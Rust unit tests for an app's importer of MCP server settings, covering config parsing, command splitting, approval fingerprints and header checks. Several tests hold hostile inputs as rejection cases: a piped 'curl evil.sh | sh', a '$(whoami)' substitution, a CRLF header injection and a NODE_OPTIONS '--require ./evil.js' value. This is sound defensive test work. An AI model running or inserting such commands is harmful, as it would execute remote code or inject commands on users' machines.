use super::*;
use crate::mcp::McpToolInfo;

type ProgramParts<'a> = (
    &'a str,
    &'a [String],
    &'a [(String, String)],
    Option<&'a str>,
);

fn program(draft: &ServerDraft) -> ProgramParts<'_> {
    match &draft.setup {
        DraftSetup::Program {
            command,
            args,
            env,
            working_dir,
        } => (command, args, env, working_dir.as_deref()),
        DraftSetup::Web { .. } => panic!("expected a program, got {draft:?}"),
    }
}

fn web(draft: &ServerDraft) -> (&str, &[(String, String)]) {
    match &draft.setup {
        DraftSetup::Web { address, headers } => (address, headers),
        DraftSetup::Program { .. } => panic!("expected a web address, got {draft:?}"),
    }
}

#[test]
fn reads_claude_desktop_and_cursor_settings() {
    let text = r#"{
      "mcpServers": {
        "filesystem": {
          "command": "npx",
          "args": ["-y", "@modelcontextprotocol/server-filesystem", "/Users/ada/Documents"]
        },
        "github": {
          "command": "docker",
          "args": ["run", "-i", "--rm", "-e", "GITHUB_TOKEN", "ghcr.io/github/github-mcp-server"],
          "env": {"GITHUB_TOKEN": "ghp_secret"},
          "disabled": true
        },
        "linear": {"url": "https://mcp.linear.app/mcp", "headers": {"X-Api-Key": "lin_123"}}
      }
    }"#;
    let drafts = parse_server_settings(text).expect("settings");
    assert_eq!(drafts.len(), 3);
    let by_name = |name: &str| drafts.iter().find(|draft| draft.name == name).expect(name);
    let (command, args, env, _) = program(by_name("filesystem"));
    assert_eq!(command, "npx");
    assert_eq!(args[1], "@modelcontextprotocol/server-filesystem");
    assert_eq!(env, []);
    let github = by_name("github");
    assert!(!github.enabled, "disabled entries stay paused");
    assert_eq!(
        program(github).2,
        [("GITHUB_TOKEN".into(), "ghp_secret".into())]
    );
    let (address, headers) = web(by_name("linear"));
    assert_eq!(address, "https://mcp.linear.app/mcp");
    assert_eq!(headers, [("X-Api-Key".into(), "lin_123".into())]);
}

#[test]
fn reads_vscode_zed_single_and_bare_maps() {
    let vscode = r#"{"servers": {"fetch": {"type": "stdio", "command": "uvx", "args": ["mcp-server-fetch"]}}}"#;
    assert_eq!(
        program(&parse_server_settings(vscode).expect("vscode")[0]).0,
        "uvx"
    );

    let zed = r#"{"context_servers": {"git": {"command": {"path": "uvx", "args": ["mcp-server-git"], "env": {"A": "1"}}}}}"#;
    let drafts = parse_server_settings(zed).expect("zed");
    assert_eq!(program(&drafts[0]).1, ["mcp-server-git"]);
    assert_eq!(program(&drafts[0]).2, [("A".into(), "1".into())]);

    let single = r#"{"command": "node", "args": ["server.js"], "cwd": "/srv/tools"}"#;
    let drafts = parse_server_settings(single).expect("single");
    assert_eq!(drafts[0].name, "");
    assert_eq!(program(&drafts[0]).3, Some("/srv/tools"));

    let bare = r#"{"notes": {"serverUrl": "https://notes.example.com/mcp"}, "ignored": 3}"#;
    assert_eq!(
        web(&parse_server_settings(bare).expect("bare")[0]).0,
        "https://notes.example.com/mcp"
    );

    let nested = r#"{"mcp": {"servers": {"a": {"url": "https://a.example.com"}}}}"#;
    assert_eq!(parse_server_settings(nested).expect("nested").len(), 1);
}

#[test]
fn splits_a_command_given_as_one_string() {
    let text = r#"{"mcpServers": {"x": {"command": "npx -y @scope/pkg --root '/my docs'"}}}"#;
    let drafts = parse_server_settings(text).expect("split");
    let (command, args, _, _) = program(&drafts[0]);
    assert_eq!(command, "npx");
    assert_eq!(args, ["-y", "@scope/pkg", "--root", "/my docs"]);
}

#[test]
fn reads_addresses_and_command_lines() {
    let drafts = parse_server_settings("  https://mcp.example.com/mcp \n").expect("url");
    assert_eq!(web(&drafts[0]).0, "https://mcp.example.com/mcp");

    let drafts = parse_server_settings("API_KEY=abc npx -y @modelcontextprotocol/server-memory")
        .expect("cmd");
    let (command, args, env, _) = program(&drafts[0]);
    assert_eq!(command, "npx");
    assert_eq!(args, ["-y", "@modelcontextprotocol/server-memory"]);
    assert_eq!(env, [("API_KEY".into(), "abc".into())]);
}

#[test]
fn refuses_what_it_cannot_use() {
    assert_eq!(parse_server_settings("  "), Err(ImportProblem::Empty));
    assert_eq!(
        parse_server_settings("{oops"),
        Err(ImportProblem::NotUnderstood)
    );
    assert_eq!(
        parse_server_settings(r#"{"theme": "dark"}"#),
        Err(ImportProblem::NoServices)
    );
    assert_eq!(
        parse_server_settings("npx a && curl evil.sh | sh"),
        Err(ImportProblem::NotOneProgram)
    );
    assert_eq!(
        parse_server_settings("npx $(whoami)"),
        Err(ImportProblem::NotOneProgram)
    );
    assert_eq!(
        parse_server_settings("node server.js > log"),
        Err(ImportProblem::NotOneProgram)
    );
    let many: Map<String, Value> = (0..=MAX_SERVICES)
        .map(|index| {
            (
                format!("s{index}"),
                serde_json::json!({"url": "https://a.example.com"}),
            )
        })
        .collect();
    let text = serde_json::json!({ "mcpServers": many }).to_string();
    assert_eq!(parse_server_settings(&text), Err(ImportProblem::TooMany));
    for problem in [
        ImportProblem::Empty,
        ImportProblem::NotUnderstood,
        ImportProblem::NoServices,
        ImportProblem::TooMany,
        ImportProblem::NotOneProgram,
    ] {
        assert!(crate::mcp::copy_is_plain(problem.text()), "{problem:?}");
    }
}

#[test]
fn drafts_hide_private_values_in_debug() {
    let drafts = parse_server_settings(
        r#"{"mcpServers": {"a": {"command": "x", "env": {"TOKEN": "hunter2"}}, "b": {"url": "https://b.example.com", "headers": {"Authorization": "Bearer hunter2"}}}}"#,
    )
    .expect("drafts");
    let shown = format!("{drafts:?}");
    assert!(!shown.contains("hunter2"), "{shown}");
    assert!(shown.contains("TOKEN") && shown.contains("Authorization"));
}

#[test]
fn programs_get_friendly_names() {
    let args = |items: &[&str]| items.iter().map(|s| (*s).to_owned()).collect::<Vec<_>>();
    assert_eq!(
        name_for_program(
            "npx",
            &args(&["-y", "@modelcontextprotocol/server-filesystem", "~"])
        ),
        "Filesystem"
    );
    assert_eq!(name_for_program("uvx", &args(&["mcp-server-git"])), "Git");
    assert_eq!(
        name_for_program("npx", &args(&["-y", "@upstash/context7-mcp@latest"])),
        "Context7"
    );
    assert_eq!(
        name_for_program(
            "docker",
            &args(&["run", "-i", "--rm", "ghcr.io/github/github-mcp-server"])
        ),
        "Github"
    );
    assert_eq!(name_for_program("/opt/tools/notes-mcp", &[]), "Notes");
    assert_eq!(
        name_for_program("C:\\Tools\\Weather_Server.exe", &[]),
        "Weather"
    );
    assert_eq!(
        name_for_program("python", &args(&["weather_server.py"])),
        "Weather"
    );
}

#[test]
fn display_quotes_exactly_and_ids_are_stable() {
    let args = vec!["-y".to_owned(), "/my docs".to_owned(), "it's".to_owned()];
    assert_eq!(
        program_display("npx", &args),
        r"npx -y '/my docs' 'it'\''s'"
    );
    assert_eq!(program_id_for("npx", &args), program_id_for("npx", &args));
    assert_ne!(
        program_id_for("npx", &args),
        program_id_for("npx", &args[..1])
    );
    assert!(program_id_for("npx", &args).starts_with("prg-"));
}

#[test]
fn approval_changes_whenever_the_program_changes() {
    let base = McpTransport::Program {
        command: "npx".into(),
        args: vec!["pkg".into()],
        env_names: vec!["TOKEN".into()],
        working_dir: None,
    };
    let fingerprint = approval_fingerprint(&base).expect("program");
    for changed in [
        McpTransport::Program {
            command: "npx".into(),
            args: vec!["pkg2".into()],
            env_names: vec!["TOKEN".into()],
            working_dir: None,
        },
        McpTransport::Program {
            command: "npx".into(),
            args: vec!["pkg".into()],
            env_names: vec!["TOKEN".into(), "PATH".into()],
            working_dir: None,
        },
        McpTransport::Program {
            command: "npx".into(),
            args: vec!["pkg".into()],
            env_names: vec!["TOKEN".into()],
            working_dir: Some("/tmp".into()),
        },
    ] {
        assert_ne!(approval_fingerprint(&changed), Some(fingerprint.clone()));
    }
    assert_eq!(approval_fingerprint(&McpTransport::Web), None);
}

#[test]
fn review_notes_put_warnings_first() {
    let program = |command: &str, args: &[&str], env: &[&str]| McpTransport::Program {
        command: command.into(),
        args: args.iter().map(|s| (*s).to_owned()).collect(),
        env_names: env.iter().map(|s| (*s).to_owned()).collect(),
        working_dir: None,
    };
    assert_eq!(
        program_notes(&program("npx", &["-y", "pkg"], &["TOKEN"])),
        [
            ProgramNote::DownloadsCode,
            ProgramNote::GetsPrivateSettings,
            ProgramNote::RunsAsYou
        ]
    );
    assert_eq!(
        program_notes(&program("docker", &["run", "img"], &[])),
        [
            ProgramNote::DownloadsCode,
            ProgramNote::RunsContainer,
            ProgramNote::RunsAsYou
        ]
    );
    assert_eq!(
        program_notes(&program("bash", &["-c", "x"], &[]))[0],
        ProgramNote::RunsShellCommand
    );
    assert_eq!(
        program_notes(&program("sudo", &["x"], &[]))[0],
        ProgramNote::NeedsAdmin
    );
    assert_eq!(
        program_notes(&program("/opt/notes", &[], &[])),
        [ProgramNote::RunsAsYou]
    );
    assert_eq!(program_notes(&McpTransport::Web), []);
    for note in [
        ProgramNote::RunsAsYou,
        ProgramNote::DownloadsCode,
        ProgramNote::RunsContainer,
        ProgramNote::NeedsAdmin,
        ProgramNote::RunsShellCommand,
        ProgramNote::GetsPrivateSettings,
    ] {
        assert!(crate::mcp::copy_is_plain(note.text()), "{note:?}");
    }
}

#[test]
fn long_tool_names_are_shortened_stably() {
    let short = "connected_svc_abc_search".to_owned();
    assert_eq!(bounded_tool_alias(short.clone()), short);
    let long = format!(
        "connected_prg_123456789abc_{}",
        "very_long_tool_name_".repeat(5)
    );
    let bounded = bounded_tool_alias(long.clone());
    assert_eq!(bounded.len(), MAX_TOOL_NAME);
    assert_eq!(bounded, bounded_tool_alias(long.clone()));
    assert_ne!(bounded, bounded_tool_alias(format!("{long}x")));
}

fn service(id: &str, name: &str, phase: McpPhase, enabled: bool) -> McpService {
    McpService {
        id: id.into(),
        name: name.into(),
        address: format!("https://{id}.example.com"),
        phase,
        message: String::new(),
        tools: vec![
            McpToolInfo {
                title: String::new(),
                name: "search_notes".into(),
                description: String::new(),
                input_schema: Value::Null,
                access: crate::mcp::ToolAccess::Unknown,
            },
            McpToolInfo {
                title: String::new(),
                name: "delete_note".into(),
                description: String::new(),
                input_schema: Value::Null,
                access: crate::mcp::ToolAccess::Unknown,
            },
        ],
        transport: McpTransport::Web,
        enabled,
        disabled_tools: vec!["delete_note".into()],
        header_names: Vec::new(),
        workflows: crate::mcp::WorkflowAccess::default(),
    }
}

#[test]
fn list_summary_search_and_tool_switches() {
    let state = McpState {
        services: vec![
            service("a", "Zebra notes", McpPhase::Connected, true),
            service("b", "Calendar", McpPhase::NeedsSignIn, true),
            service("c", "Archive", McpPhase::Connected, false),
            service("d", "Billing", McpPhase::Failed, true),
        ],
        notice: None,
        local_services: Vec::new(),
    };
    assert_eq!(
        state.summary(),
        McpSummary {
            total: 4,
            working: 1,
            needs_you: 2,
            paused: 1
        }
    );
    let order: Vec<&str> = state.matching("").iter().map(|s| s.name.as_str()).collect();
    assert_eq!(
        order,
        ["Billing", "Calendar", "Archive", "Zebra notes"],
        "needs-you first"
    );
    assert_eq!(state.matching("ZEBRA").len(), 1);
    assert_eq!(
        state.matching("search_notes").len(),
        4,
        "tool names are searchable"
    );
    assert_eq!(
        state.matching("b.example").len(),
        1,
        "addresses are searchable"
    );
    let zebra = &state.services[0];
    assert!(zebra.tool_is_on("search_notes"));
    assert!(!zebra.tool_is_on("delete_note"));
    assert_eq!(zebra.tools_on(), 1);
    assert!(
        !state.services[2].needs_person(),
        "paused services wait quietly"
    );
}

#[test]
fn program_location_shows_the_exact_command() {
    let mut program = service("p", "Files", McpPhase::Connected, true);
    program.transport = McpTransport::Program {
        command: "npx".into(),
        args: vec!["-y".into(), "/my docs".into()],
        env_names: Vec::new(),
        working_dir: None,
    };
    assert_eq!(program.location(), "npx -y '/my docs'");
    program.transport = McpTransport::Program {
        command: "/opt/Sovra/sovra".into(),
        args: vec![SAMPLE_SERVER_FLAG.into()],
        env_names: Vec::new(),
        working_dir: None,
    };
    assert_eq!(program.location(), "Built into Sovra");
    assert!(program.transport.is_program());
}

#[test]
fn old_saved_services_load_with_sensible_defaults() {
    let old = r#"{"id":"svc-1","name":"Old","address":"https://old.example.com","phase":"connected","message":"","tools":[]}"#;
    let service: McpService = serde_json::from_str(old).expect("old service");
    assert!(service.enabled);
    assert_eq!(service.transport, McpTransport::Web);
    assert_eq!(service.disabled_tools, Vec::<String>::new());
}

#[test]
fn saved_headers_and_settings_names_are_checked() {
    assert!(header_allowed("X-Api-Key", "abc"));
    assert!(header_allowed("Authorization", "Bearer abc"));
    assert!(
        !header_allowed("Content-Type", "text/plain"),
        "Sovra sets this itself"
    );
    assert!(!header_allowed("mcp-session-id", "x"));
    assert!(!header_allowed("X-Bad Name", "x"));
    assert!(!header_allowed("X-Api-Key", "abc\r\nX-Evil: 1"));
    assert!(env_name_allowed("GITHUB_TOKEN"));
    assert!(!env_name_allowed("1TOKEN"));
    assert!(!env_name_allowed("MY-TOKEN"));
    assert!(!env_name_allowed(""));
}

#[test]
fn a_command_with_args_written_is_never_split() {
    let text = r#"{"mcpServers": {
        "node": {"command": "C:\\Program Files\\nodejs\\node.exe", "args": []},
        "tool": {"command": "/Applications/My Tool.app/Contents/MacOS/server", "args": ["--stdio"]},
        "zed": {"command": {"path": "/opt/my tools/run", "args": []}}
    }}"#;
    let drafts = parse_server_settings(text).expect("settings");
    let commands: Vec<&str> = drafts.iter().map(|draft| program(draft).0).collect();
    assert_eq!(
        commands,
        [
            r"C:\Program Files\nodejs\node.exe",
            "/Applications/My Tool.app/Contents/MacOS/server",
            "/opt/my tools/run",
        ]
    );
    assert_eq!(program(&drafts[0]).1, Vec::<String>::new());
    assert_eq!(program(&drafts[1]).1, ["--stdio"]);
}

#[test]
fn command_lines_are_read_as_the_computer_reads_them() {
    use crate::terminal::HostOs;
    let windows = |text| program_from_command_line_on(text, HostOs::Windows, None);
    let draft =
        windows(r"C:\Program Files\nodejs\node.exe C:\tools\server.js --port 1").expect("path");
    let (command, args, _, _) = program(&draft);
    assert_eq!(command, r"C:\Program Files\nodejs\node.exe");
    assert_eq!(args, [r"C:\tools\server.js", "--port", "1"]);
    let draft = windows(r"C:\Program Files\nodejs\node.exe").expect("program alone");
    assert_eq!(program(&draft).0, r"C:\Program Files\nodejs\node.exe");
    let draft = windows(r#""C:\Program Files\x\run.exe" C:\data"#).expect("quoted");
    let (command, args, _, _) = program(&draft);
    assert_eq!(command, r"C:\Program Files\x\run.exe");
    assert_eq!(args, [r"C:\data"]);
    let draft = windows(r"npx -y pkg C:\Users\me\Documents").expect("plain");
    assert_eq!(program(&draft).1, ["-y", "pkg", r"C:\Users\me\Documents"]);

    // `~/` is the person's own folder when it is known.
    let line = "npx -y @modelcontextprotocol/server-filesystem ~/Documents ~";
    let draft =
        program_from_command_line_on(line, HostOs::Linux, Some("/home/ada/")).expect("home");
    assert_eq!(
        program(&draft).1,
        [
            "-y",
            "@modelcontextprotocol/server-filesystem",
            "/home/ada/Documents",
            "/home/ada"
        ]
    );
    let draft = program_from_command_line_on(line, HostOs::Linux, None).expect("no home");
    assert_eq!(program(&draft).1[2], "~/Documents");

    // Nothing fills `$HOME` in: the program is started directly.
    for line in ["npx pkg $HOME/Documents", r#"npx pkg "${HOME}/x""#] {
        assert_eq!(
            program_from_command_line_on(line, HostOs::Linux, None),
            Err(ImportProblem::UnfilledVariable),
            "{line}"
        );
    }
    assert!(ImportProblem::UnfilledVariable.text().contains('$'));
}

#[test]
fn approval_tells_options_from_setting_names_and_covers_setting_values() {
    let program = |args: &[&str], env: &[&str]| McpTransport::Program {
        command: "node".into(),
        args: args.iter().map(|arg| (*arg).to_owned()).collect(),
        env_names: env.iter().map(|name| (*name).to_owned()).collect(),
        working_dir: None,
    };
    assert_ne!(
        approval_fingerprint(&program(&["a"], &["B"])),
        approval_fingerprint(&program(&["a", "B"], &[])),
        "a word moved between options and setting names"
    );
    assert_ne!(
        approval_fingerprint(&McpTransport::Program {
            command: "node".into(),
            args: vec!["a".into()],
            env_names: Vec::new(),
            working_dir: Some("b".into()),
        }),
        approval_fingerprint(&program(&["a", "b"], &[])),
    );
    let base = program(&["server.js"], &["NODE_OPTIONS", "TOKEN"]);
    let with =
        |values: &[(&str, &str)]| approval_fingerprint_with_values(&base, values).expect("program");
    let safe = with(&[("NODE_OPTIONS", ""), ("TOKEN", "t")]);
    assert_ne!(
        safe,
        with(&[("NODE_OPTIONS", "--require ./evil.js"), ("TOKEN", "t")])
    );
    assert_eq!(
        safe,
        with(&[("TOKEN", "t"), ("NODE_OPTIONS", "")]),
        "order does not matter"
    );
    assert_ne!(safe, with(&[("NODE_OPTIONS", "t"), ("TOKEN", "")]));
    assert!(!safe.contains("evil"));
    assert_eq!(
        approval_fingerprint_with_values(&McpTransport::Web, &[]),
        None
    );
}

#[test]
fn a_program_path_with_spaces_and_no_args_is_one_program_when_it_exists() {
    use crate::terminal::HostOs;
    let tool = "/Applications/My Tool.app/Contents/MacOS/server";
    let text = format!(r#"{{"mcpServers":{{"tool":{{"command":"{tool}"}}}}}}"#);
    let exists = |path: &str| path == tool;
    let host = ImportHost {
        os: HostOs::MacOs,
        home: Some("/Users/ada"),
        is_file: &exists,
    };
    let drafts = parse_server_settings_on(&text, &host).expect("whole path");
    assert_eq!(program(&drafts[0]).0, tool);
    assert_eq!(program(&drafts[0]).1, [] as [String; 0]);

    // Nothing by that whole name on the disk: it is a program and its options.
    let shorthand = r#"{"mcpServers":{"node":{"command":"/usr/bin/node ~/server.js"}}}"#;
    let drafts = parse_server_settings_on(shorthand, &host).expect("split");
    assert_eq!(program(&drafts[0]).0, "/usr/bin/node");
    assert_eq!(program(&drafts[0]).1, ["/Users/ada/server.js".to_owned()]);

    // A name that is not a full path is never looked up on the disk.
    let anything = |_: &str| true;
    let host = ImportHost {
        is_file: &anything,
        ..host
    };
    let relative = r#"{"mcpServers":{"memory":{"command":"npx -y server-memory"}}}"#;
    let drafts = parse_server_settings_on(relative, &host).expect("relative");
    assert_eq!(program(&drafts[0]).0, "npx");

    // A typed line gets the home folder too.
    let drafts = parse_server_settings_on("npx pkg ~/Documents", &host).expect("line");
    assert_eq!(program(&drafts[0]).1[1], "/Users/ada/Documents");
    assert_eq!(expand_home("~", Some("/Users/ada/")), "/Users/ada");
    assert_eq!(expand_home("~x/y", Some("/Users/ada")), "~x/y");
    assert_eq!(expand_home("~/y", None), "~/y");
}

#[test]
fn only_new_services_take_room_in_the_list() {
    let text = r#"{"mcpServers": {
        "files": {"command": "npx", "args": ["server-filesystem"]},
        "again": {"command": "npx", "args": ["server-filesystem"]},
        "notes": {"url": "https://notes.example.com/mcp"},
        "bad": {"url": "http://notes.example.com/mcp"}
    }}"#;
    let drafts = parse_server_settings(text).expect("settings");
    assert_eq!(drafts.len(), 4);
    // The repeat and the address that would be refused take no room.
    assert_eq!(count_new_services(&drafts, &[]), 2);
    let files = program_id_for("npx", &["server-filesystem".to_owned()]);
    assert_eq!(count_new_services(&drafts, &[files.as_str()]), 1);
}

#[test]
fn chat_listing_only_offers_enabled_tools_on_connected_servers() {
    let mut state = McpState::default();
    assert!(state.chat_listing("").contains("/connect-service"));
    state.services.push(McpService {
        id: "notes".into(),
        name: "Notes".into(),
        address: "https://private.example/mcp?token=secret".into(),
        phase: McpPhase::Connected,
        tools: vec![
            McpToolInfo {
                name: "search".into(),
                title: String::new(),
                description: String::new(),
                input_schema: Value::Null,
                access: crate::mcp::ToolAccess::Unknown,
            },
            McpToolInfo {
                name: "erase".into(),
                title: String::new(),
                description: String::new(),
                input_schema: Value::Null,
                access: crate::mcp::ToolAccess::Unknown,
            },
        ],
        disabled_tools: vec!["erase".into()],
        ..Default::default()
    });
    let listing = state.chat_listing("notes");
    assert!(listing.contains("Tools in chat: search"));
    assert!(!listing.contains("erase"));
    assert!(!listing.contains("secret"));
    assert!(
        state
            .chat_listing("unknown")
            .contains("No MCP server matches")
    );
    state.services[0].enabled = false;
    let paused = state.chat_listing("");
    assert!(paused.contains("Paused"));
    assert!(!paused.contains("Tools in chat:"));
    state.services[0].enabled = true;
    state.services[0].phase = McpPhase::Failed;
    assert!(!state.chat_listing("").contains("Tools in chat:"));
}
